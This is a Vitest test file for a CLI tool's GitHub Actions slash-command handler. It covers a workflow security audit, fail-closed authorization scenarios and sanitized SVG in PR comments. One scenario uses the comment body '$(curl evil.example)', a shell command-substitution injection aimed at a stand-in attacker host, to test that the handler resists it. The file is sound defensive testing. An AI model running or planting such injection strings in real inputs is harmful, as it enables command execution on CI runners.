import { readFileSync, readdirSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { CliApplication } from '../../packages/cli/src/domain/application.js';
import type { SlashActionGitHubPort } from '../../packages/cli/src/domain/ports.js';
import { WorkflowSecurityAuditor } from '../../packages/cli/src/domain/workflow-audit.js';

describe('AC-11: Hardened GitHub Actions & Allowlisted Slash Commands (FIX-AC11-EVENTS)', () => {
  it('audits all repository .github/workflows/*.yml files with zero security violations', () => {
    const wfDir = '.github/workflows';
    const files = readdirSync(wfDir).filter((f) => f.endsWith('.yml') || f.endsWith('.yaml'));
    expect(files.length).toBeGreaterThanOrEqual(3);

    for (const file of files) {
      const content = readFileSync(join(wfDir, file), 'utf8');
      const violations = WorkflowSecurityAuditor.auditYaml(file, content);
      expect(violations, `Security violations in ${file}: ${JSON.stringify(violations)}`).toEqual([]);
    }
  });

  it('executes FIX-AC11-EVENTS fail-closed authorization scenarios', async () => {
    const scenarios = [
      {
        name: 'EVT-NON-PR',
        isPullRequest: false,
        authorAssociation: 'OWNER',
        livePerm: 'admin' as const,
        body: '/c4 diff',
        expectPost: false,
      },
      {
        name: 'EVT-UNAUTH-ASSOC',
        isPullRequest: true,
        authorAssociation: 'NONE',
        livePerm: 'none' as const,
        body: '/c4 diff',
        expectPost: false,
      },
      {
        name: 'EVT-READ-ONLY',
        isPullRequest: true,
        authorAssociation: 'COLLABORATOR',
        livePerm: 'read' as const,
        body: '/c4 impact',
        expectPost: false,
      },
      {
        name: 'EVT-AUTH-INJECT',
        isPullRequest: true,
        authorAssociation: 'COLLABORATOR',
        livePerm: 'write' as const,
        body: '/c4 impact $(curl evil.example)',
        expectPost: true,
      },
    ];

    for (const sc of scenarios) {
      const posted: string[] = [];
      const ghPort: SlashActionGitHubPort = {
        getCollaboratorPermission: async () => sc.livePerm,
        getPullRequestMeta: async () => ({ baseRef: 'main', headRef: 'feat', baseSha: 'base', headSha: 'head' }),
        postIssueComment: async (_o, _r, _pr, body) => {
          posted.push(body);
          return { id: 101, htmlUrl: 'https://github.com/acme/widget/pull/42#issuecomment-101' };
        },
      };

      const app = new CliApplication({
        output: { writeStdout: () => {}, writeStderr: () => {} },
        configReader: { exists: async () => false, readText: async () => '' },
        artifactWriter: { writeFile: async () => {} },
        worktreeFs: {
          resolveRef: async (ref) => ({ inputRef: ref, sha: ref }),
          listFiles: async () => [],
          readFile: async () => '',
        },
        gitFs: {
          resolveRef: async (ref) => ({ inputRef: ref, sha: ref }),
          listFiles: async () => [{ path: 'architecture/model.c4' }],
          readFile: async () => 'sys = system "Sys" {}',
        },
        compiler: {
          compile: async (ref) => ({
            snapshot: {
              ref: ref.sha,
              elements: [
                {
                  fqn: 'c1.sys',
                  kind: 'system',
                  title: ref.sha === 'head' ? 'Sys v2' : 'Sys',
                  parentFqn: null,
                  tags: [],
                  metadata: {},
                  sourceRange: { file: 'architecture/model.c4', startLine: 1, endLine: 1 },
                },
              ],
              relations: [],
            },
            diagnostics: [],
          }),
          dispose: async () => {},
        },
        layoutEngine: {
          layoutSvg: async () => '<svg></svg>',
          layoutJson: async () => ({ name: 'G', objects: [], edges: [] }),
        },
        spaServer: {
          start: async () => ({ url: 'http://127.0.0.1:0', port: 0 }),
          stop: async () => {},
          openBrowser: async () => {},
        },
        githubPort: ghPort,
        slashEnv: {
          isPullRequest: sc.isPullRequest,
          authorAssociation: sc.authorAssociation,
          commentBody: sc.body,
          owner: 'acme',
          repo: 'widget',
          prNumber: 42,
          actor: 'contributor',
          studioBaseUrl: 'https://contrapunctum.dev',
        },
      });

      const code = await app.run(['action', 'slash-command']);
      expect(code.toNumeric(), sc.name).toBe(0);
      expect(posted.length === 1, sc.name).toBe(sc.expectPost);
    }
  });

  it('renders sanitized SVG inside /c4 diff PR comment card (AC-11)', async () => {
    const posted: string[] = [];
    const ghPort: SlashActionGitHubPort = {
      getCollaboratorPermission: async () => 'write',
      getPullRequestMeta: async () => ({ baseRef: 'main', headRef: 'feat', baseSha: 'base', headSha: 'head' }),
      postIssueComment: async (_o, _r, _pr, body) => {
        posted.push(body);
        return { id: 202, htmlUrl: 'https://github.com/acme/widget/pull/42#issuecomment-202' };
      },
    };

    const app = new CliApplication({
      output: { writeStdout: () => {}, writeStderr: () => {} },
      configReader: { exists: async () => false, readText: async () => '' },
      artifactWriter: { writeFile: async () => {} },
      worktreeFs: {
        resolveRef: async (ref) => ({ inputRef: ref, sha: ref }),
        listFiles: async () => [],
        readFile: async () => '',
      },
      gitFs: {
        resolveRef: async (ref) => ({ inputRef: ref, sha: ref }),
        listFiles: async () => [{ path: 'architecture/model.c4' }],
        readFile: async () => 'sys = system "Sys" {}',
      },
      compiler: {
        compile: async (ref) => ({
          snapshot: {
            ref: ref.sha,
            elements: [
              {
                fqn: 'c1.sys',
                kind: 'system',
                title: ref.sha === 'head' ? 'Sys v2' : 'Sys',
                parentFqn: null,
                tags: [],
                metadata: {},
                sourceRange: { file: 'architecture/model.c4', startLine: 1, endLine: 1 },
              },
            ],
            relations: [],
          },
          diagnostics: [],
        }),
        dispose: async () => {},
      },
      layoutEngine: {
        layoutSvg: async () => '<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>',
        layoutJson: async () => ({ name: 'G', objects: [], edges: [] }),
      },
      spaServer: {
        start: async () => ({ url: 'http://127.0.0.1:0', port: 0 }),
        stop: async () => {},
        openBrowser: async () => {},
      },
      githubPort: ghPort,
      slashEnv: {
        isPullRequest: true,
        authorAssociation: 'MEMBER',
        commentBody: '/c4 diff --theme dark',
        owner: 'acme',
        repo: 'widget',
        prNumber: 42,
        actor: 'maintainer',
        studioBaseUrl: 'https://contrapunctum.dev',
      },
    });

    const code = await app.run(['action', 'slash-command']);
    expect(code.toNumeric()).toBe(0);
    expect(posted).toHaveLength(1);
    expect(posted[0]).toContain('## Contrapunctum C1–C3 PR Delta');
    expect(posted[0]).toContain('<svg viewBox="0 0 10 10">');
  });
});
